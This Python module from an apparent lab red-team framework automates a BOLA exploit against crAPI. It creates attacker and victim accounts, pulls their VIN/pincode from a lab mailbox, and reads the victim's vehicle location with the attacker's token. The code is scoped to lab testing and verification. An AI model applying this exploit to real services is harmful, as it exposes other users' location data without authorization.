"""crAPI vehicle-location BOLA (Y-11, chain step 2): another account's vehicle location,
read by its vehicleId, with no ownership check.

Real path and parameters, copied from `services/red/specs/crapi-openapi.json` (never
guessed, per CLAUDE.md's "never invent" rule): `GET /identity/api/v2/vehicle/{vehicleId}/
location` (`bearerAuth`).

`add_vehicle` needs the `vin`/`pincode` of the account's own pre-seeded vehicle. crAPI mails
those to each new account (subject "Welcome to crAPI": "Your vehicle information is VIN: ...
and Pincode: ..."); the values are generated per account and per instance, so the OpenAPI
spec's documented example (`"vin": "0IOJO38SMVL663989"`, `"pincode": "9896"`) is rejected with
403 on a live instance -- confirmed on this lab's crAPI (2026-12-17; see the Y-11 evidence
file). So instead of hard-coding them, we read each account's VIN/pincode back from its own
signup mail through MailHog, which the lab proxy exposes under `<crapi>/mailhog/` (same host,
still inside the scope guard).

Same shape as Y-07's `bola.py` on Juice Shop's basket, applied to crAPI: two throwaway lab
accounts, each adds its own vehicle, each reads its own vehicle's location (ground truth for
whose data that is), then the attacker reads the victim's vehicleId. `BolaOracle` (shared
with `bola.py`) decides from the owner marker, not the status code.
"""

import json
import re
import secrets

from red.adapters.http import HttpResult, HttpTool
from red.domains.web.token_checks import LAB_PASSWORD, LOGIN_PATH, SIGNUP_PATH
from red.lab import CRAPI
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, Proof, Verdict, VerifiedFinding
from red.verify.oracles.bola import BolaOracle
from red.verify.oracles.oob import new_token

VEHICLES_PATH = "/identity/api/v2/vehicle/vehicles"
ADD_VEHICLE_PATH = "/identity/api/v2/vehicle/add_vehicle"
LOCATION_PATH = "/identity/api/v2/vehicle/{vehicle_id}/location"
# MailHog (the lab mailbox) behind the same proxy host as crAPI; see module docstring.
MAILHOG_SEARCH_PATH = "/api/v2/search"
# crAPI's "Welcome to crAPI" mail, after HTML tags are stripped: "... VIN: <17 chars> ...
# Pincode: <digits> ...". A VIN may contain letters and digits (the spec example has I and O),
# so the character class is not the strict VIN charset.
_VEHICLE_SEED = re.compile(r"VIN:\s*([A-Z0-9]{17}).*?Pincode:\s*(\d{3,6})", re.S)


def _signup(http: HttpTool, base_url: str, email: str) -> bool:
    result = http.request(
        "POST", base_url.rstrip("/") + SIGNUP_PATH,
        json={"email": email, "name": "lab-user", "number": _random_phone_number(), "password": LAB_PASSWORD},
    )
    return result.status in (200, 201)


def _random_phone_number() -> str:
    """crAPI requires each account's phone number to be unique."""
    return str(secrets.randbelow(9_000_000_000) + 1_000_000_000)


def _login(http: HttpTool, base_url: str, email: str) -> str | None:
    result = http.request(
        "POST", base_url.rstrip("/") + LOGIN_PATH, json={"email": email, "password": LAB_PASSWORD},
    )
    if result.status != 200:
        return None
    try:
        token = json.loads(result.text)["token"]
    except (ValueError, KeyError, TypeError):
        return None
    return token if isinstance(token, str) and token else None


def _seed_from_email(http: HttpTool, mailhog_base: str, email: str) -> tuple[str, str] | None:
    """Read this account's own VIN/pincode back from the signup mail crAPI sent it.

    Returns `(vin, pincode)` or None if the mail is not there yet or cannot be parsed. The
    request goes through the same scoped `HttpTool`, so the scope guard still applies.
    """
    mailbox = email.split("@", 1)[0]
    result = http.request(
        "GET", mailhog_base.rstrip("/") + MAILHOG_SEARCH_PATH, params={"kind": "to", "query": mailbox}
    )
    if result.status != 200:
        return None
    try:
        items = json.loads(result.text).get("items", [])
    except ValueError:
        return None
    for item in items if isinstance(items, list) else []:
        raw = (item.get("Raw") or {}).get("Data", "") if isinstance(item, dict) else ""
        # undo quoted-printable soft line breaks (a VIN can be split across one), then drop HTML tags
        unwrapped = (raw or "").replace("=\r\n", "").replace("=\n", "").replace("=3D", "=")
        text = re.sub(r"<[^>]+>", " ", unwrapped)
        match = _VEHICLE_SEED.search(text)
        if match:
            return match.group(1), match.group(2)
    return None


def _add_vehicle(http: HttpTool, base_url: str, bearer: str, vin: str, pincode: str) -> bool:
    result = http.request(
        "POST", base_url.rstrip("/") + ADD_VEHICLE_PATH, headers={"Authorization": f"Bearer {bearer}"},
        json={"vin": vin, "pincode": pincode},
    )
    return result.status == 200


def _own_vehicle_id(http: HttpTool, base_url: str, bearer: str) -> str | None:
    result = http.request("GET", base_url.rstrip("/") + VEHICLES_PATH, headers={"Authorization": f"Bearer {bearer}"})
    if result.status != 200:
        return None
    try:
        vehicles = json.loads(result.text)
    except ValueError:
        return None
    if not isinstance(vehicles, list) or not vehicles:
        return None
    vehicle_id = vehicles[0].get("uuid") if isinstance(vehicles[0], dict) else None
    return vehicle_id if isinstance(vehicle_id, str) and vehicle_id else None


def _location(http: HttpTool, base_url: str, bearer: str, vehicle_id: str) -> HttpResult:
    path = LOCATION_PATH.format(vehicle_id=vehicle_id)
    return http.request("GET", base_url.rstrip("/") + path, headers={"Authorization": f"Bearer {bearer}"})


def _owner_car_id(result: HttpResult) -> str | None:
    """`carId` in the location response is the vehicle's own id -- the owner marker here."""
    try:
        car_id = json.loads(result.text)["carId"]
    except (ValueError, KeyError, TypeError):
        return None
    return car_id if isinstance(car_id, str) else None


def _candidate(base_url: str) -> Candidate:
    return Candidate(
        domain="business_logic",
        title="BOLA: another user's vehicle location is readable by vehicleId",
        cwe_id="CWE-639",
        stride_category="Elevation of Privilege",
        mitre_technique_id="T1190",
        target=base_url.rstrip("/") + LOCATION_PATH,
        severity="high",
    )


def run(
    http: HttpTool, *, base_url: str = CRAPI, mailhog_base: str | None = None,
    attacker_email: str | None = None, victim_email: str | None = None,
) -> VerifiedFinding | None:
    """Live attempt against a target. Returns a finding only if the oracle verifies it.

    `mailhog_base` defaults to `<base_url>/mailhog`, where the lab proxy serves MailHog.
    """
    base = base_url.rstrip("/")
    mailbox_base = (mailhog_base or base + "/mailhog").rstrip("/")
    candidate = _candidate(base)
    attacker_email = attacker_email or f"vbola-a-{new_token()}@horusmart.lab"
    victim_email = victim_email or f"vbola-v-{new_token()}@horusmart.lab"

    def inconclusive(reason: str) -> VerifiedFinding | None:
        proof = Proof(BolaOracle.name, "two accounts, each with its own vehicle", reason)
        return keep(candidate, Verdict.INCONCLUSIVE, proof)  # logs the drop, returns None

    def claim_own_vehicle(email: str, token: str, who: str) -> str | None:
        """Read the account's emailed VIN/pincode, add the vehicle, return its id (or None, logged)."""
        seed = _seed_from_email(http, mailbox_base, email)
        if seed is None:
            inconclusive(f"could not read {who}'s VIN/pincode from its signup mail")
            return None
        if not _add_vehicle(http, base, token, *seed):
            inconclusive(f"{who}'s add_vehicle failed with the emailed VIN/pincode")
            return None
        vehicle_id = _own_vehicle_id(http, base, token)
        if vehicle_id is None:
            inconclusive(f"could not read back {who}'s own vehicle id")
        return vehicle_id

    _signup(http, base, attacker_email)
    attacker_token = _login(http, base, attacker_email)
    if attacker_token is None:
        return inconclusive(f"login failed for {attacker_email}")
    attacker_vehicle_id = claim_own_vehicle(attacker_email, attacker_token, "attacker")
    if attacker_vehicle_id is None:
        return None  # already logged as inconclusive

    _signup(http, base, victim_email)
    victim_token = _login(http, base, victim_email)
    if victim_token is None:
        return inconclusive(f"login failed for {victim_email}")
    victim_vehicle_id = claim_own_vehicle(victim_email, victim_token, "victim")
    if victim_vehicle_id is None:
        return None  # already logged as inconclusive
    if attacker_vehicle_id == victim_vehicle_id:
        return inconclusive("both accounts share one vehicle id; nothing to cross over")

    victim_own = _location(http, base, victim_token, victim_vehicle_id)
    attacker_own = _location(http, base, attacker_token, attacker_vehicle_id)
    cross = _location(http, base, attacker_token, victim_vehicle_id)

    verdict, proof = BolaOracle(
        victim_own, attacker_own, cross, extract_owner=_owner_car_id,
        requests=[
            {"method": "GET", "path": LOCATION_PATH.format(vehicle_id=victim_vehicle_id),
             "note": "victim reads own vehicle location (truth)"},
            {"method": "GET", "path": LOCATION_PATH.format(vehicle_id=attacker_vehicle_id),
             "note": "attacker reads own vehicle location"},
            {"method": "GET", "path": LOCATION_PATH.format(vehicle_id=victim_vehicle_id),
             "note": "attacker reads victim's vehicle location"},
        ],
    ).judge()
    return keep(candidate, verdict, proof)
